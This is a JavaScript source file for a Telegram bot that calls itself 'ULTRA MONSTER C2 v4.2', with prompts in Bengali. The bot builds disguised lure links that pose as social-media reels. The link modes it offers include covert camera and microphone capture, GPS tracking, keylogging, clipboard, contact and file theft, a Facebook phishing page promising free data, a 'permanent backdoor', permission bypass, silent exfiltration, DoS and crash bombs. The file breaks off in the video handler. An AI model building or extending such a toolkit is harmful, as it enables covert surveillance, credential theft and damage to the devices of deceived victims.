// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
// v4.2 — debug build, env validation, /debug command, verbose logging
const { Telegraf, Markup } = require('telegraf');

const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const DOMAIN = (process.env.DOMAIN || '').replace(/\/$/, '');

// ---- ENV VALIDATION (loud fail) ----
if (!BOT_TOKEN) {
  console.error('❌ FATAL: BOT_TOKEN env var missing');
}
if (!DOMAIN) {
  console.error('❌ FATAL: DOMAIN env var missing');
}
if (!ADMIN_CHAT_ID) {
  console.error('⚠️ WARNING: ADMIN_CHAT_ID env var missing (reports will fail)');
}

const WEBHOOK_URL = DOMAIN ? `${DOMAIN}/api/bot` : null;

let bot = null;
try {
  if (BOT_TOKEN) {
    bot = new Telegraf(BOT_TOKEN);
    console.log('✅ Telegraf instance created');
  } else {
    console.error('❌ Telegraf NOT created — BOT_TOKEN empty');
  }
} catch (e) {
  console.error('❌ Telegraf construction failed:', e.message);
}

const userStates = {};
const pendingMedia = {};
const pendingReel = {};

// ============================================================
// WEBHOOK MANAGEMENT
// ============================================================
let _webhookSet = false;
async function ensureWebhook() {
  if (_webhookSet || !bot || !WEBHOOK_URL) return;
  _webhookSet = true;
  try {
    const me = await bot.telegram.getMe();
    console.log(`✅ Bot identity: @${me.username} (${me.id})`);
    const info = await bot.telegram.getWebhookInfo();
    console.log(`📡 Current webhook: ${info.url || '(none)'}`);
    if (info.url !== WEBHOOK_URL) {
      console.log(`🔧 Setting webhook → ${WEBHOOK_URL}`);
      await bot.telegram.setWebhook(WEBHOOK_URL, { drop_pending_updates: false });
      console.log('✅ Webhook set');
    } else {
      console.log('✅ Webhook already correct');
    }
  } catch (e) {
    console.error('❌ Webhook setup failed:', e.message);
    _webhookSet = false;
  }
}

// ============================================================
// GLOBAL MEDIA STORAGE
// ============================================================
let GLOBAL_PHOTO = null;
let GLOBAL_VIDEO = null;
let GLOBAL_SOCIAL = { url: 'https://www.facebook.com/reel/1549284960354872', platform: 'facebook' };
let GLOBAL_CUSTOM_THUMB = null;

const MODE_SOCIAL_MAP = {};

const SHORT_MODE = {
  cf: 'cam_front', cb: 'cam_back',
  vf: 'vid_front_5', vb: 'vid_back_5',
  mi: 'mic_10', gp: 'loc_gps',
  ga: 'gallery', sc: 'screen',
  sr: 'screenrec_60', kl: 'keylog',
  cl: 'clipboard', nw: 'network',
  ba: 'battery', fu: 'fakeupdate',
  mf: 'massfile', ph: 'phish',
  pa: 'panic', vo: 'volume',
  df: 'deface', ct: 'contact',
  nt: 'notif', ds: 'dos',
  fs: 'fs', kp: 'king_persist',
  ka: 'king_auto', kb: 'king_bypass',
  se: 'silent_exfil', ss: 'silent_stealth',
  oc: 'override_crash', os: 'override_siren',
  ov: 'override_volmax', oz: 'override_freeze',
  ox: 'override_combo', op: 'override_persist',
  cpu: 'cpucheck_6', fp: 'fb_phish',
};
const REVERSE_MODE = {};
for (const k in SHORT_MODE) REVERSE_MODE[SHORT_MODE[k]] = k;

const MODE_FRIENDLY = {
  cam_front: '📸 Front Cam', cam_back: '📸 Back Cam',
  vid_front_5: '🎥 Front Video (5s)', vid_back_5: '🎥 Back Video (5s)',
  mic_10: '🎤 Mic (10s)', loc_gps: '📍 GPS',
  gallery: '📁 Gallery', screen: '🖥️ Live Screen',
  screenrec_60: '🎥 BG Screen Rec', keylog: '⌨️ Keylogger',
  clipboard: '📋 Clipboard', network: '📶 Network Info',
  battery: '🔋 Battery Drain', fakeupdate: '💣 Fake Update',
  massfile: '📂 Mass File', phish: '🕵️ Phish Page',
  panic: '🚨 Panic', volume: '🔊 GPU Bomb',
  deface: '🎭 Deface', contact: '📇 Contact Grab',
  notif: '🔔 Push Notif', dos: '🛑 DoS',
  fs: '🔄 Screen Lock', king_persist: '👑 KING Persist',
  king_auto: '📸 Auto-Cam', king_bypass: '🔓 Bypass',
  silent_exfil: '💎 Silent Exfil', silent_stealth: '🕵️ Stealth',
  override_crash: '💥 Crash', override_siren: '🔊 Siren',
  override_volmax: '⚡ Vol Overdrive', override_freeze: '🌀 Freeze',
  override_combo: '🔥 MEGA Combo', override_persist: '💀 Persist',
  cpucheck_6: '⚙️ CPU Stress', fb_phish: '🛡️ FB Phish',
};

function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeSocialToken(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url).trim();
  if (platform === 'facebook') {
    const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/);
    if (m) return 'F' + m[1];
  }
  if (platform === 'instagram') {
    const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/);
    if (m) return 'I' + m[1];
  }
  if (platform === 'youtube') {
    const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/);
    if (m) return 'Y' + m[1];
  }
  if (platform === 'tiktok') {
    const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/);
    if (m) return 'T' + m[1];
  }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

function isValidSocialUrl(input) {
  if (!input) return false;
  const s = String(input).trim();
  if (/^https?:\/\/\S+$/i.test(s)) return true;
  if (/^\d{6,}$/.test(s)) return true;
  return false;
}

function modeToShort(mode) {
  if (REVERSE_MODE[mode]) return REVERSE_MODE[mode];
  const m = mode.match(/^(.+?)_(\d+)$/);
  if (m) {
    const base = m[1], dur = m[2];
    if (base === 'mic') return 'mi' + dur;
    if (base === 'vid_front') return 'vf' + dur;
    if (base === 'vid_back') return 'vb' + dur;
    if (base === 'screenrec') return 'sr' + dur;
    if (base === 'cpucheck') return 'cpu' + dur;
  }
  return mode;
}

function makeToken() { return Math.random().toString(36).substring(2, 8); }
function getSocialForMode(mode) { return MODE_SOCIAL_MAP[mode] || GLOBAL_SOCIAL; }
function b64url(s) { return Buffer.from(s, 'utf8').toString('base64url'); }

// ============================================================
// LINK BUILDERS
// ============================================================
function buildPhotoLink(token, mode) {
  if (!GLOBAL_PHOTO || !DOMAIN) return null;
  return `${DOMAIN}/r/P${b64url(GLOBAL_PHOTO.url)}?m=${modeToShort(mode)}&t=${token}&preview=1`;
}
function buildVideoLink(token, mode) {
  if (!GLOBAL_VIDEO || !DOMAIN) return null;
  return `${DOMAIN}/r/V${b64url(GLOBAL_VIDEO.url)}?m=${modeToShort(mode)}&t=${token}&preview=1`;
}
function buildSocialThumbLink(token, mode, customThumbUrl) {
  if (!DOMAIN) return null;
  const social = getSocialForMode(mode);
  const shortReel = encodeSocialToken(social.url, social.platform);
  const shortMode = modeToShort(mode);
  let extra = '';
  if (customThumbUrl) extra = `&ct=${encodeURIComponent(b64url(customThumbUrl))}`;
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}&preview=1${extra}`;
}
function buildSocialShortLink(token, mode) {
  if (!DOMAIN) return null;
  const social = getSocialForMode(mode);
  const shortReel = encodeSocialToken(social.url, social.platform);
  return `${DOMAIN}/r/${shortReel}?m=${modeToShort(mode)}&t=${token}`;
}
function buildFbPhishLink(token) {
  if (!DOMAIN) return null;
  return `${DOMAIN}/r/Xfb?m=fp&t=${token}&preview=1`;
}

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);

const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notif', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);

const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'gen_fb_phish|fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);

const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE', 'menu_override')]
]);

const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo', 'link_override_combo')],
  [Markup.button.callback('⬅️ SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

function buildReelSetterMenu() {
  const p = GLOBAL_PHOTO ? '✅' : '❌';
  const v = GLOBAL_VIDEO ? '✅' : '❌';
  const s = GLOBAL_SOCIAL ? '✅' : '❌';
  const c = GLOBAL_CUSTOM_THUMB ? '✅' : '❌';
  return Markup.inlineKeyboard([
    [Markup.button.callback(`${p} 📷 Set Photo`, 'rs_photo')],
    [Markup.button.callback(`${v} 🎥 Set Video`, 'rs_video')],
    [Markup.button.callback(`${s} 🌐 Set Social Link`, 'rs_social')],
    [Markup.button.callback(`${c} 🖼 Set Custom Thumbnail`, 'rs_custom_thumb')],
    [Markup.button.callback('📋 View current media', 'rs_view')],
    [Markup.button.callback('🧹 Clear all media', 'rs_clear')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ]);
}

const platformMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('📘 Facebook', `plat_facebook|${sessionId}`), Markup.button.callback('📷 Instagram', `plat_instagram|${sessionId}`)],
  [Markup.button.callback('▶️ YouTube', `plat_youtube|${sessionId}`), Markup.button.callback('🎵 TikTok', `plat_tiktok|${sessionId}`)],
  [Markup.button.callback('🌐 Other', `plat_other|${sessionId}`)],
  [Markup.button.callback('❌ Cancel', `plat_cancel|${sessionId}`)],
]);

const thumbMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('🖼 Auto Thumbnail (scrape source)', `thumb_auto|${sessionId}`)],
  [Markup.button.callback('🖼 Use Custom Thumbnail', `thumb_custom|${sessionId}`)],
  [Markup.button.callback('✂️ No Thumbnail (short link)', `thumb_none|${sessionId}`)],
]);

const linkTypeMenu = (mode) => Markup.inlineKeyboard([
  [Markup.button.callback('📷 Photo Link', `gen_photo|${mode}`)],
  [Markup.button.callback('🎥 Video Link', `gen_video|${mode}`)],
  [Markup.button.callback('🖼 Social + Thumbnail', `gen_social_thumb|${mode}`)],
  [Markup.button.callback('✂️ Social Short', `gen_social_short|${mode}`)],
  [Markup.button.callback('🎯 FB Phish (single link)', `gen_fb_phish|${mode}`)],
]);

// ============================================================
// REGISTER HANDLERS (only if bot exists)
// ============================================================
if (bot) {
  bot.start((ctx) => {
    const p = GLOBAL_PHOTO ? '✅' : '❌';
    const v = GLOBAL_VIDEO ? '✅' : '❌';
    const s = GLOBAL_SOCIAL ? `✅ ${GLOBAL_SOCIAL.platform}` : '❌';
    const c = GLOBAL_CUSTOM_THUMB ? '✅' : '❌';
    return ctx.reply(
      '🎯 *ULTRA MONSTER C2 v4.2*\n\n' +
      `📷 Photo: ${p}\n🎥 Video: ${v}\n🌐 Social: ${s}\n🖼 Custom Thumb: ${c}\n\n` +
      'Menu থেকে mode বেছে নাও:',
      { parse_mode: 'Markdown', ...menuNormal }
    ).catch(e => console.error('start reply err:', e.message));
  });

  bot.command('debug', async (ctx) => {
    try {
      const me = await bot.telegram.getMe();
      const info = await bot.telegram.getWebhookInfo();
      const status =
        `🔧 *DEBUG STATUS*\n\n` +
        `✅ Bot: @${me.username}\n` +
        `🆔 ID: \`${me.id}\`\n\n` +
        `🌐 DOMAIN: \`${DOMAIN || '❌ MISSING'}\`\n` +
        `📡 Webhook: \`${info.url || '❌ NONE'}\`\n` +
        `📨 Pending: \`${info.pending_update_count || 0}\`\n` +
        `❌ Last Error: \`${info.last_error_message || 'none'}\`\n` +
        `🕐 Last Error Date: \`${info.last_error_date ? new Date(info.last_error_date * 1000).toISOString() : 'none'}\`\n\n` +
        `💬 ADMIN_CHAT: \`${ADMIN_CHAT_ID || '❌ MISSING'}\`\n` +
        `📷 Photo set: ${GLOBAL_PHOTO ? '✅' : '❌'}\n` +
        `🎥 Video set: ${GLOBAL_VIDEO ? '✅' : '❌'}\n` +
        `🌐 Social: \`${GLOBAL_SOCIAL ? GLOBAL_SOCIAL.platform : 'none'}\`\n` +
        `🖼 Custom Thumb: ${GLOBAL_CUSTOM_THUMB ? '✅' : '❌'}`;
      return ctx.reply(status, { parse_mode: 'Markdown' });
    } catch (e) {
      return ctx.reply(`❌ Debug failed: ${e.message}`);
    }
  });

  bot.command('resetwebhook', async (ctx) => {
    try {
      if (!WEBHOOK_URL) return ctx.reply('❌ DOMAIN env var missing — cannot reset');
      await bot.telegram.deleteWebhook({ drop_pending_updates: false });
      await bot.telegram.setWebhook(WEBHOOK_URL);
      _webhookSet = true;
      return ctx.reply(`✅ Webhook reset → ${WEBHOOK_URL}`);
    } catch (e) {
      return ctx.reply(`❌ Reset failed: ${e.message}`);
    }
  });

  bot.on('callback_query', async (ctx) => {
    try {
      await handleCallback(ctx);
    } catch (e) {
      console.error('callback err:', e.message, e.stack);
      ctx.answerCbQuery('❌ error: ' + e.message.slice(0, 100)).catch(()=>{});
    }
  });

  bot.on('text', async (ctx) => {
    try {
      await handleText(ctx);
    } catch (e) {
      console.error('text err:', e.message, e.stack);
      ctx.reply('❌ error: ' + e.message.slice(0, 200)).catch(()=>{});
    }
  });

  bot.on('photo', async (ctx) => {
    try {
      await handlePhoto(ctx);
    } catch (e) {
      console.error('photo err:', e.message, e.stack);
      ctx.reply('❌ photo error: ' + e.message.slice(0, 200)).catch(()=>{});
    }
  });

  bot.on('video', async (ctx) => {
    try {
      await handleVideo(ctx);
    } catch (e) {
      console.error('video err:', e.message, e.stack);
      ctx.reply('❌ video error: ' + e.message.slice(0, 200)).catch(()=>{});
    }
  });

  bot.catch((err) => { console.error('Bot global error:', err && err.message); });
}

// ============================================================
// CALLBACK HANDLER
// ============================================================
async function handleCallback(ctx) {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  if (action === 'menu_normal')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{}); }
  if (action === 'menu_middle')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{}); }
  if (action === 'menu_extreme')  { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{}); }
  if (action === 'menu_super')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{}); }
  if (action === 'menu_king')     { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{}); }
  if (action === 'menu_phish')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🛡️ *FB PHISHING*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{}); }
  if (action === 'menu_silent')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{}); }
  if (action === 'menu_override') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{}); }

  if (action === 'menu_reelset') {
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n' +
      `📷 Photo: ${GLOBAL_PHOTO ? '`' + GLOBAL_PHOTO.url.slice(0, 50) + '...`' : '_(not set)_'}\n` +
      `🎥 Video: ${GLOBAL_VIDEO ? '`' + GLOBAL_VIDEO.url.slice(0, 50) + '...`' : '_(not set)_'}\n` +
      `🌐 Social: ${GLOBAL_SOCIAL ? '`' + GLOBAL_SOCIAL.platform + '`' : '_(not set)_'}\n` +
      `🖼 Custom Thumb: ${GLOBAL_CUSTOM_THUMB ? '✅ set' : '_(not set)_'}`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'rs_photo') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_photo';
    return ctx.reply('📷 *Photo Set*\n\nছবি পাঠাও (photo হিসেবে):', { parse_mode: 'Markdown' });
  }
  if (action === 'rs_video') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_video';
    return ctx.reply('🎥 *Video Set*\n\nVideo পাঠাও (video হিসেবে):', { parse_mode: 'Markdown' });
  }
  if (action === 'rs_social') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_social';
    return ctx.reply(
      '🌐 *Social Link Set*\n\nReel/video link পাঠাও:\n\n• `https://www.facebook.com/reel/...`\n• `https://www.instagram.com/reel/...`\n• `https://youtu.be/...`\n• `https://www.tiktok.com/...`',
      { parse_mode: 'Markdown' }
    );
  }
  if (action === 'rs_custom_thumb') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'rs_await_custom_thumb';
    return ctx.reply('🖼 *Custom Thumbnail*\n\nছবি পাঠাও:', { parse_mode: 'Markdown' });
  }
  if (action === 'rs_view') {
    await ctx.answerCbQuery().catch(()=>{});
    const lines = ['📋 *Current Media*', ''];
    lines.push(`📷 Photo: ${GLOBAL_PHOTO ? '`' + GLOBAL_PHOTO.url.slice(0, 80) + '`' : '_(not set)_'}`);
    lines.push(`🎥 Video: ${GLOBAL_VIDEO ? '`' + GLOBAL_VIDEO.url.slice(0, 80) + '`' : '_(not set)_'}`);
    lines.push(`🌐 Social: ${GLOBAL_SOCIAL ? '`' + GLOBAL_SOCIAL.platform + '` — ' + GLOBAL_SOCIAL.url : '_(not set)_'}`);
    lines.push(`🖼 Custom Thumb: ${GLOBAL_CUSTOM_THUMB ? '✅ set' : '_(not set)_'}`);
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
  }
  if (action === 'rs_clear') {
    GLOBAL_PHOTO = null;
    GLOBAL_VIDEO = null;
    GLOBAL_CUSTOM_THUMB = null;
    for (const k of Object.keys(MODE_SOCIAL_MAP)) delete MODE_SOCIAL_MAP[k];
    await ctx.answerCbQuery('✅ Cleared', { show_alert: true });
    return ctx.editMessageText('🎬 *REEL SETTER*\n\n_Cleared._', { parse_mode: 'Markdown', ...buildReelSetterMenu() }).catch(()=>{});
  }

  if (action.startsWith('plat_')) {
    const parts = action.split('|');
    const platformKey = parts[0].replace('plat_', '');
    const sessionId = parts[1];
    const pending = pendingReel[sessionId];

    if (platformKey === 'cancel') {
      delete pendingReel[sessionId];
      delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText('❌ Cancelled.', ...buildReelSetterMenu()).catch(()=>{});
    }
    if (!pending) return ctx.answerCbQuery('❌ expired', { show_alert: true });

    GLOBAL_SOCIAL = { url: pending.url, platform: platformKey };
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      `✅ *Social saved*\n\n📘 \`${platformKey}\`\n🔗 ${pending.url}\n\nThumbnail handling:`,
      { parse_mode: 'Markdown', ...thumbMenu(sessionId) }
    ).catch(()=>{});
  }

  if (action.startsWith('thumb_')) {
    const parts = action.split('|');
    const choice = parts[0].replace('thumb_', '');
    const sessionId = parts[1];

    if (choice === 'custom') {
      delete pendingReel[sessionId];
      userStates[chatId] = 'rs_await_custom_thumb';
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.reply('🖼 *Custom Thumbnail*\n\nছবি পাঠাও:', { parse_mode: 'Markdown' });
    }
    delete pendingReel[sessionId];
    delete userStates[chatId];
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      `✅ *Social ready*\n\n📘 \`${GLOBAL_SOCIAL.platform}\`\n🖼 \`${choice}\``,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'ask_vid_front') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec):'); }
  if (action === 'ask_cpucheck')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  if (action.startsWith('gen_')) {
    const parts = action.split('|');
    const kind = parts[0].replace('gen_', '');
    const mode = parts[1] || 'cam_front';
    const token = makeToken();
    await ctx.answerCbQuery().catch(()=>{});

    if (kind === 'photo') {
      const link = buildPhotoLink(token, mode);
      if (!link) return ctx.reply('❌ Photo set নেই অথবা DOMAIN missing।');
      return ctx.reply(`📷 *Photo Link*\n\nMode: \`${mode}\`\n\n🔗\n\`${link}\``, { parse_mode: 'Markdown' });
    }
    if (kind === 'video') {
      const link = buildVideoLink(token, mode);
      if (!link) return ctx.reply('❌ Video set নেই অথবা DOMAIN missing।');
      return ctx.reply(`🎥 *Video Link*\n\nMode: \`${mode}\`\n\n🔗\n\`${link}\``, { parse_mode: 'Markdown' });
    }
    if (kind === 'social_thumb') {
      const thumbUrl = GLOBAL_CUSTOM_THUMB ? GLOBAL_CUSTOM_THUMB.url : null;
      const link = buildSocialThumbLink(token, mode, thumbUrl);
      if (!link) return ctx.reply('❌ DOMAIN missing।');
      return ctx.reply(`🖼 *Social + Thumb*\n\nMode: \`${mode}\`\n🌐 \`${GLOBAL_SOCIAL.platform}\`\n\n🔗\n\`${link}\``, { parse_mode: 'Markdown' });
    }
    if (kind === 'social_short') {
      const link = buildSocialShortLink(token, mode);
      if (!link) return ctx.reply('❌ DOMAIN missing।');
      return ctx.reply(`✂️ *Social Short*\n\nMode: \`${mode}\`\n\n🔗\n\`${link}\``, { parse_mode: 'Markdown' });
    }
    if (kind === 'fb_phish') {
      const link = buildFbPhishLink(token);
      if (!link) return ctx.reply('❌ DOMAIN missing।');
      return ctx.reply(`🎯 *FB Phish*\n\n🔗\n\`${link}\``, { parse_mode: 'Markdown' });
    }
  }

  if (action.startsWith('link_')) {
    const mode = action.replace('link_', '');
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(`${friendly} (\`${mode}\`)\n\nকোন ধরনের link?`, { parse_mode: 'Markdown', ...linkTypeMenu(mode) });
  }

  ctx.answerCbQuery().catch(()=>{});
}

// ============================================================
// TEXT HANDLER
// ============================================================
async function handleText(ctx) {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  if (state === 'rs_await_social') {
    if (!isValidSocialUrl(text)) return ctx.reply('❌ এইটা reel link মনে হচ্ছে না।');
    const autoDetected = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingReel[sessionId] = { url: text, platform: autoDetected };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Link ধরা পড়েছে\n\n🔗 ${text}\n\n🤖 Auto: \`${autoDetected}\`\n\nConfirm:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid 1-300.');
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    delete userStates[chatId];
    return ctx.reply(`✅ Mode: \`${mode}\`\n\nকোন link?`, { parse_mode: 'Markdown', ...linkTypeMenu(mode) });
  }

  if (isValidSocialUrl(text)) {
    const platform = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingReel[sessionId] = { url: text, platform };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Reel (\`${platform}\`)\n\n${text}\n\nConfirm:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  ctx.reply('❓ কিছুই মিললো না।\n\n/start → OVERRIDE → REEL SETTER');
}

// ============================================================
// PHOTO HANDLER
// ============================================================
async function handlePhoto(ctx) {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  if (state !== 'rs_await_photo' && state !== 'rs_await_custom_thumb') return;

  const photos = ctx.message.photo;
  const largest = photos[photos.length - 1];

  let fileUrl = null;
  try {
    const link = await ctx.telegram.getFileLink(largest.file_id);
    fileUrl = link.href || String(link);
  } catch (e) {
    try {
      const file = await ctx.telegram.getFile(largest.file_id);
      fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${file.file_path}`;
    } catch (e2) { fileUrl = null; }
  }
  if (!fileUrl) return ctx.reply('❌ URL resolve failed.');

  if (state === 'rs_await_custom_thumb') {
    GLOBAL_CUSTOM_THUMB = { url: fileUrl, fileId: largest.file_id };
    delete userStates[chatId];
    return ctx.reply(`✅ *Custom thumbnail set!*\n\n🔗 ${fileUrl.slice(0, 80)}...`, { parse_mode: 'Markdown', ...buildReelSetterMenu() });
  }

  GLOBAL_PHOTO = { url: fileUrl, fileId: largest.file_id };
  delete userStates[chatId];
  return ctx.reply(`✅ *Photo set!*\n\n🔗 ${fileUrl.slice(0, 80)}...`, { parse_mode: 'Markdown', ...buildReelSetterMenu() });
}

// ============================================================
// VIDEO HANDLER
// ============================================================
async function handleVideo(ctx) {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  if (state !== 'rs_await_video') return;

  const video = ctx.message.video;
  let fileUrl = null;
  try {
    const link = await ctx.telegram.getFileLink(video.file_id);
    fileUrl = link.href || String(link);
  } catch (e) {
    try {
      const file = await ctx.telegram.getFile(video.file_id);
